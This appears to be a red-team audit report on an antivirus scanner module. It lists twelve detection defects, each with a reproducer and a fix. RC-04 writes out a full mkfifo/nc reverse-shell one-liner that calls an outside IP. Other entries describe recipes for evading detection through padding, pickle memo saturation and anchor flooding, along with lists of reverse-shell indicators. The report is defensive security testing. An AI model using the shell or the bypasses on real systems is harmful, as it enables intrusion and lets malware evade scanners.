# HearthProbe Deep v1 — Round 1 Independent Red-Team Audit

**Role:** Independent Read-Only Red-Team Auditor (Law 4 & Law 5)  
**Branch:** `research/hpd1/redteam` (branched from `6ffc35d`; **`HearthAV/` strictly untouched**)  
**Suite:** [round1_wargame.py](file:///home/self/.gemini/antigravity/worktrees/00630ddb-c8cf-4339-8c5d-7cea3dad6713/subagent-Independent-Red-Team-Auditor-self-5d8649fb/research/hearthprobe_deep_v1/redteam/round1_wargame.py)  
**Results:** [rt1_results.json](file:///home/self/.gemini/antigravity/worktrees/00630ddb-c8cf-4339-8c5d-7cea3dad6713/subagent-Independent-Red-Team-Auditor-self-5d8649fb/research/hearthprobe_deep_v1/redteam/rt1_results.json)  
**Date:** December 27, 2026

---

## 1. Verdict

> **VERDICT: `REVISE`**

Session 13 (`HearthProbe Deep v1` @ `6ffc35d`) shows strong engineering on core anti-spoofing, ReDoS immunity, provenance dissonance separation, sparse-hole skipping, and HearthMesh VoI/battery ceilings, **but fails Round 1 adversarial acceptance** due to **`20/100` adversarial bypasses**, **`3/19` benign-twin false positives (`15.79%` FPR — gate `0.00%`)**, and **`12` real structural defects (`RC-01`–`RC-12`)** including **two `CRITICAL` defects** that corrupt valid `.pt`/`.safetensors` artifacts and fire `T4` Critical false alarms on plain JSON, CSV, and `.safetensors` files.

---

## 2. Execution Summary & Verified Metrics

| Metric | Value | Gate / Target | Status |
| :--- | :---: | :---: | :---: |
| KVM Guest Kernel | `Linux 6.8.0-163-generic #163-Ubuntu SMP PREEMPT_DYNAMIC` (`x86_64`, Python `3.12.3`) | Air-gapped KVM | PASS |
| Total Records Executed | `120` (`100` adv + `19` twins + `1` parity check) | `>= 50` adv, `>= 15` twins | PASS |
| Adversarial Probes Passed | **`80 / 100`** (`80.00%`) | `100.00%` | **FAIL** |
| Benign Minimal-Pair Twins | **`16 / 19`** (**`3` FPs, `15.79%` FPR**) | `0.00%` FPR | **FAIL** |
| HearthMesh Cost/Catalog Parity | **`1 / 1`** (`4.50` / `1.50`) | `100%` | PASS |
| Corpus SHA-256 Overlap | **`0 / 239`** digests | `0` overlap | PASS |
| Max ReDoS Latency (256 KiB bombs) | **`5.01 ms`** (Latin + Cyrillic combining marks) | `< 250 ms` | PASS |
| Total Wargame Runtime | `11,941.57 ms` | `< 240 s` | PASS |
| `HearthAV/` Diff | Empty (`0` files modified) | Strictly read-only | PASS |

*(Note: 3 synthetic pickle fixture typos in our initial draft — `0x59` vs `POP` `b"0"` and `p0\x00` vs `BINPUT` `b"q\x00"` — were corrected and re-verified in the KVM VM before recording the final metrics above; all 3 valid PickleBall `MEMOIZE`/`BINGET`/`LONG_BINGET`/`BINPUT` probes passed.)*

### Per-Class Pass Summary

- **C1 (Streaming, Sparse, Boundary, PELT & File Safety):** `10/16` passed (`6` fails — `RC-03`, `RC-04`, `RC-05`). Note: 6 MiB oscillating PELT worst-case ran well under `2.5 s` and `<= 32 MiB` heap; 48 MiB sparse buried tail and `64 KiB`/`128 KiB` splits passed.
- **C2 (Info-Theory, Low-Entropy Packing & Blind XOR):** `18/22` passed (`2` adv fails, `2` twin FPs — `RC-02`, `RC-12`). All 6 prime repeating-key XOR lengths (`7, 13, 29, 37, 53, 59`) on text passed, plus nibble/zero/space-stuffed & b64 CSPRNG.
- **C3 (AI/ML Supply-Chain: Pickle, PyTorch ZIP, Safetensors, GGUF):** `24/34` passed (`9` adv fails, `1` twin FP — `RC-01`, `RC-02`, `RC-07`, `RC-08`, `RC-09`, `RC-10`, `RC-11`).
- **C4 (Chameleon & LLM-Polymorphic LOTL):** `20/21` passed (`1` adv fail — `RC-06`). All 5 Chameleon 256 B probes and all 5 benign script twins passed (`0.00%` FP).
- **C5 (Provenance, Cross-View & Monotonicity):** `9/11` passed (`2` monotonicity fails — `RC-06`). Provenance verified/tampered/symlink-rejected and `u >= 0.35` capped/opaque floors all passed.
- **C6 (HearthMesh `CUE_DEEP_PROBE` VoI, Anti-Echo & Battery Ceiling):** `4/4` passed (`0` defects; anti-echo, forged/replayed nonce, 500-event battery flood `<= 21 wakes/min` & emergency reserve, VoI monotonicity & NaN/Inf/bool fail-closed all passed).
- **C7 (Hostile UI-Spoofing, ReDoS & Forbidden Reassurance):** `13/13` passed (`0` defects; max ReDoS `5.01 ms`).

---

## 3. Discovered Defects (`RC-01` – `RC-12`)

### `RC-01` — `CRITICAL`: `buf.strip(b"\x00")` corrupts binary ZIP EOCD and `.safetensors` tensors
- **Location:** `HearthAV/src/scanning/hearthprobe_deep.py` (`_probe_bytes_impl`, lines 939–945)
- **Probes Hit:** `c3_pt_nonstandard_pkl_member` (FN), `c3_pt_multi_pkl_second_evil` (FN), `c3_twin_clean_safetensors` (FP)
- **Minimal Reproducer:** Pass a valid PyTorch ZIP (ending in EOCD zero comment length `\x00\x00`) or a valid `.safetensors` file (ending in zero-initialized tensor bytes) to `deep_probe_bytes()`.
- **Root Cause:** `core = buf.strip(b"\x00"); work = core if core else buf` strips valid trailing NUL bytes before calling `_inspect_window_bytes()`. `audit_pytorch_zip()` fails with `BadZipFile: File is not a zip file` (silently blinding PyTorch ZIP scanning!), and `audit_safetensors_bytes()` sees a truncated `body_len` and emits false `safetensors.offset_oob:w1, w2`.
- **Recommended Structural Fix:** Pass unmodified `buf` to all binary/archive/ML auditors (`audit_pytorch_zip`, `audit_safetensors_bytes`, `audit_pickle_bytes`, `audit_gguf_bytes`, ELF/ZIP analyzers) and `classify_file_nature()`. Restrict NUL stripping strictly to text/script specialist decoding (`run_hearthshell_specialists`).

### `RC-02` — `CRITICAL`: Blind repeating-key XOR emits `T4` Critical false positives on benign JSON, CSV, and `.safetensors`
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_rules.py` (`_verify_xor_plaintext` lines 348–389, `detect_repeating_xor` lines 392–456); `HearthAV/src/scanning/hearthprobe_deep.py` (`_run_deep_rules_on_bytes` lines 702–723)
- **Probes Hit:** `c2_twin_json` (`T4`, `key_len=2`), `c2_twin_csv` (`T4`, `key_len=43`), `c3_twin_clean_safetensors` (`T4`, `key_len=13`). Also triggered accidental false XOR hits on `c3_pkl_memo_saturation_4096` (`key_len=2`) and `c3_st_trailing_unreferenced_payload` (`key_len=6`).
- **Minimal Reproducer:** Call `hpr.detect_repeating_xor()` on structured JSON (`raw_pr=1.0`, `as_ratio=0.596`), timestamped CSV (`raw_pr=1.0`, `as_ratio=0.767`), or a valid `.safetensors` header.
- **Root Cause:** `_verify_xor_plaintext()` rejects 100%-printable JSON/CSV because punctuation/digits fall outside narrow prose thresholds, allowing Gate 2 to accept bogus keys (e.g., `b"\x02\x00"` on JSON or a 43-byte garbage key on CSV) that lift `as_ratio`. Blind XOR also runs un-gated over known structured binary formats (`.safetensors`, `.pkl`, `.gguf`, ZIP).
- **Recommended Structural Fix:** (1) Short-circuit `detect_repeating_xor()` whenever raw `printable_ratio >= 0.90` and raw NUL density `< 0.01` (already readable text/JSON/CSV/code); (2) skip blind XOR on recognized structured binary formats unless specifically invoked on an opaque carved blob; (3) require recovered plaintext to strictly improve printability/English likelihood over the raw input and enforce a minimum column sample density (e.g., `n >= key_len * 8` for `key_len >= 16`).

### `RC-03` — `HIGH`: `stream_deep_scan()` opens paths without `O_NOFOLLOW`, `O_NONBLOCK`, or `S_ISREG` checks
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_stream.py` (`stream_deep_scan`, line 629)
- **Probes Hit:** `c1_stream_deep_scan_symlink_nofollow` (followed symlink and scanned target `bytes_scanned=54`), `c1_stream_deep_scan_fifo_safety` (blocked indefinitely in kernel `open()` until 1.5 s subprocess timeout).
- **Minimal Reproducer:** Call `hps.stream_deep_scan(symlink_or_fifo_path, power="ac")`.
- **Root Cause:** Raw `os.open(str(p), os.O_RDONLY)` bypasses the `O_PATH | O_CLOEXEC | O_NOFOLLOW` + `stat.S_ISREG` + `O_NONBLOCK` discipline implemented in `hearthprobe_deep._open_regular_nofollow`.
- **Recommended Structural Fix:** Reuse `scan_files.regular()` (or an identical `O_PATH | O_NOFOLLOW` + `S_ISREG` + `O_NONBLOCK` opener) in `stream_deep_scan()`. On rejection, fail closed with `limits=["file:not_regular"]`, `coverage_ratio=0.0`, and `is_opaque=True`.

### `RC-04` — `HIGH`: Decoy anchor flood exhausts `MAX_CARVE_REGIONS = 16` and blinds `stream_deep_scan()`
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_stream.py` (`stream_deep_scan`, lines 669–674)
- **Probe Hit:** `c1_anchor_flood_exhaustion` (`18` benign `# use curl https://docs.example/...` lines consumed all 16 carve slots, hiding a real `mkfifo + nc` reverse shell at offset `2,359,296`).
- **Minimal Reproducer:** Create a file containing 18 spaced `curl ` comment lines followed by `mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 198.51.100.99 4444 >/tmp/f`.
- **Root Cause:** `merged[:MAX_CARVE_REGIONS]` takes only the first 16 regions sorted by file offset without prioritizing high-severity anchors over low-signal tokens like `curl ` or continuing past clean decoy regions.
- **Recommended Structural Fix:** Assign anchor priority tiers (e.g., `mkfifo`, `/dev/tcp/`, `bash -i`, `os.dup2`, `STACK_GLOBAL`, `\x7fELF`, `GGUF` > generic `curl `, `wget `, `builtins`), deduplicate/cap low-priority anchor carves separately, and sort candidate regions by `(priority, offset)` before applying `MAX_CARVE_REGIONS`.

### `RC-05` — `HIGH`: `_inspect_carved_region()` omits HearthShell specialists / semantic LOTL fallback
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_stream.py` (`_inspect_carved_region`, lines 404–507)
- **Probes Hit:** `c1_split_192k_py_revshell`, `c1_dense_decoy_90pct_battery`, `c1_dense_decoy_90pct_ac` (all three accurately localized the payload offset within ~100 B, yet returned `detected=False`, `tier=T0`).
- **Minimal Reproducer:** Place a Python reverse shell inside a 256 KiB–3 MiB `.log` or `.py` file after benign log lines and call `hps.stream_deep_scan()`.
- **Root Cause:** `_inspect_carved_region()` calls `hearthprobe.scan_bytes()` (which returns `False` on log-prefixed Python reverse shells) and never invokes `hearthprobe_deep.run_hearthshell_specialists()` or `_fallback_semantic_lotl()`.
- **Recommended Structural Fix:** Invoke a cycle-free semantic LOTL / specialist pass over the full centered carved window (`carved`), not just `focused` starting at a mid-script anchor (`subprocess.`).

### `RC-06` — `HIGH`: `131,072 B` specialist truncation breaks comment-flood detection and violates monotonicity
- **Location:** `HearthAV/src/scanning/hearthprobe_deep.py` (`run_hearthshell_specialists`, line 645)
- **Probes Hit:** `c4_py_comment_flood_140k` (FN: `T4 -> T0`), `c5_mono_english_prose_prepend` (`score: 8.854 -> 0.95`, `risk: 88.54 -> 50.0`, `b: 0.7708 -> 0.0`), `c5_mono_comment_flood_prepend_160k` (`score: 8.854 -> 0.95`, `risk: 88.54 -> 50.0`, `b: 0.7708 -> 0.0`).
- **Minimal Reproducer:** Prepend `> 131 KiB` of `# comment` lines to a Python reverse shell and pass to `deep_probe_bytes()`.
- **Root Cause:** `text = cleaned[:131072].decode("utf-8", errors="ignore")` discards everything after 128 KiB, letting trivial prefix padding evict the entire malicious script.
- **Recommended Structural Fix:** Strip pure comment/blank filler lines (preserving executable lines) prior to AST cap, **and** evaluate `_fallback_semantic_lotl` across overlapping windows spanning the entire bounded buffer (`head + sliding + tail`).

### `RC-07` — `HIGH`: Pickle `PICKLE_MAX_MEMO = 4096` saturation silently blinds `STACK_GLOBAL`
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_rules.py` (`_memo_set`, lines 871–873)
- **Probe Hit:** `c3_pkl_memo_saturation_4096` (`audit_pickle_bytes()` returned `threat=False, findings=[]`; `dp_detected=True` only occurred accidentally via `RC-02` fake XOR).
- **Minimal Reproducer:** Emit 4,100 benign `BININT1 1; LONG_BINPUT i; POP` entries before storing `"os"`/`"system"` at memo indices `4101`/`4102`, then `LONG_BINGET 4101; LONG_BINGET 4102; STACK_GLOBAL; REDUCE`.
- **Root Cause:** `_memo_set()` silently drops new memo indices once `len(memo) >= PICKLE_MAX_MEMO` without recording a finding, causing `STACK_GLOBAL` to see `None.None`.
- **Recommended Structural Fix:** Emit a threat/fail-closed finding (`pickle.memo_limit_exceeded`) whenever `_memo_set()` refuses a new memo index (and elevate `pickle.op_limit_exceeded` risk explicitly).

### `RC-08` — `MEDIUM`: `deep_probe_bytes` extension/magic gating skips protocol-0 pickles and `.ckpt` PyTorch ZIPs
- **Location:** `HearthAV/src/scanning/hearthprobe_deep.py` (`_run_deep_rules_on_bytes`, lines 724–729)
- **Probes Hit:** `c3_pkl_proto0_renamed_bin` (`audit_pickle_bytes` = `True`, `deep_probe_bytes` = `False`), `c3_pt_renamed_ckpt_ext` (`audit_pytorch_zip` = `True`, `deep_probe_bytes` = `False`).
- **Root Cause:** Pickle gating only checks `.pkl`/`.pickle` or `\x80\x02..\x80\x05`; PyTorch ZIP gating only checks `.pt`/`.pth`/`.bin`.
- **Recommended Structural Fix:** Trigger `audit_pickle_bytes()` on protocol-0/1 ASCII `GLOBAL`/`INST` opcode patterns (`b"c"`/`b"i"` + newline) regardless of extension, and trigger `audit_pytorch_zip()` on `.ckpt`/`.zip`/`.pth.tar` or any `PK\x03\x04` buffer containing `.pkl`/`.pickle` entries.

### `RC-09` — `MEDIUM`: `audit_pytorch_zip()` ignores non-`.pkl`/`.pickle` members containing pickle streams
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_rules.py` (`audit_pytorch_zip`, lines 1028–1029)
- **Probe Hit:** `c3_pt_non_pkl_member_rce` (`archive/weights.state` holding protocol-4 `posix.system` RCE returned `threat=False`).
- **Root Cause:** Hard extension filter skips every member not ending in `.pkl` or `.pickle`.
- **Recommended Structural Fix:** Sniff bounded ZIP members (`<= PYTORCH_MAX_PKL_BYTES`) whose first bytes match pickle protocol magic (`\x80\x02..\x80\x05` or protocol-0 `c`/`(`) and route them through `audit_pickle_bytes()`.

### `RC-10` — `MEDIUM`: `audit_safetensors_bytes()` ignores trailing unreferenced payload bytes
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_rules.py` (`audit_safetensors_bytes`, lines 1104–1114)
- **Probe Hit:** `c3_st_trailing_unreferenced_payload` (`audit_safetensors_bytes()` returned `valid=True, threat=False` despite a 58 B unreferenced bash reverse shell appended past `prev_end`).
- **Root Cause:** Validation checks `e <= body_len` but never checks `prev_end < body_len`.
- **Recommended Structural Fix:** Flag `safetensors.trailing_unreferenced_data:<bytes>` when `body_len - max(0, prev_end) > 16` (or `> 0` after verifying alignment padding) and pass the trailing slice to content scanners.

### `RC-11` — `MEDIUM`: `audit_gguf_bytes()` Jinja2 SSTI regex & array cap bypassed by padding/index
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_rules.py` (`_JINJA_EXPR_RE` line 142, `_gguf_skip_value` line 1151)
- **Probes Hit:** `c3_gguf_v3_long_padded_expr_600` (`threat=False`), `c3_gguf_v3_array_idx_260_ssti` (`threat=False`).
- **Root Cause:** `_JINJA_EXPR_RE` caps `{{ ... }}` spans at `512` chars, and `_gguf_skip_value()` silently stops scanning string arrays after `256` elements.
- **Recommended Structural Fix:** Scan full `tokenizer.chat_template` / `template` strings for Jinja2 SSTI using a linear delimiter scan (no 512-char blind spot), raise array scanning cap or emit `gguf.array_truncated` uncertainty finding when `alen > 256`, and unescape `\xHH`/`\uHHHH` sequences before matching `_JINJA_SSTI_RE`.

### `RC-12` — `MEDIUM`: Blind repeating-key XOR misses binary ELF payloads and ASCII-preserving XOR keys
- **Location:** `HearthAV/src/scanning/hearthprobe_deep_rules.py` (`_score_xor_column` lines 329–345, `detect_repeating_xor` lines 404–410)
- **Probes Hit:** `c2_xor_prime7_elf_binary` (`ioc_ratio=182.31` — strongly flagged by Gate 1, yet failed Gate 2 recovery), `c2_xor_ascii_preserving_key` (`raw_pr=0.9302` bypassed Gate 1 despite ~7% embedded `\x00` bytes).
- **Root Cause:** `_score_xor_column()` only uses English/ASCII frequency weights (cannot recover XOR-encoded ELF binaries), and `_verify_xor_plaintext()` accepts up to 8% NUL/control bytes as "already valid plaintext".
- **Recommended Structural Fix:** (1) Require `buf.count(0) == 0` (or `< 0.005`) in the raw-plaintext early exit so NUL-studded case-flipped ASCII XOR ciphertext is still analyzed; (2) when `ioc_ratio >= 10.0` and ASCII scoring fails, run a fast bounded crib check for `b"\x7fELF"` / `b"PK\x03\x04"` / `b"\x00asm"` and validate header fields.

*(Informational note, non-defect in Round 1: `c3_gguf_v3_joiner_escape_hex` passed because `joiner` matched `_JINJA_SSTI_RE`, even though `\x5f\x5fglobals\x5f\x5f` was not unescaped; unescaping inside `audit_gguf_bytes()` is included in `RC-11` so `""['\x5f\x5fglobals\x5f\x5f']` without `joiner` is also blocked.)*
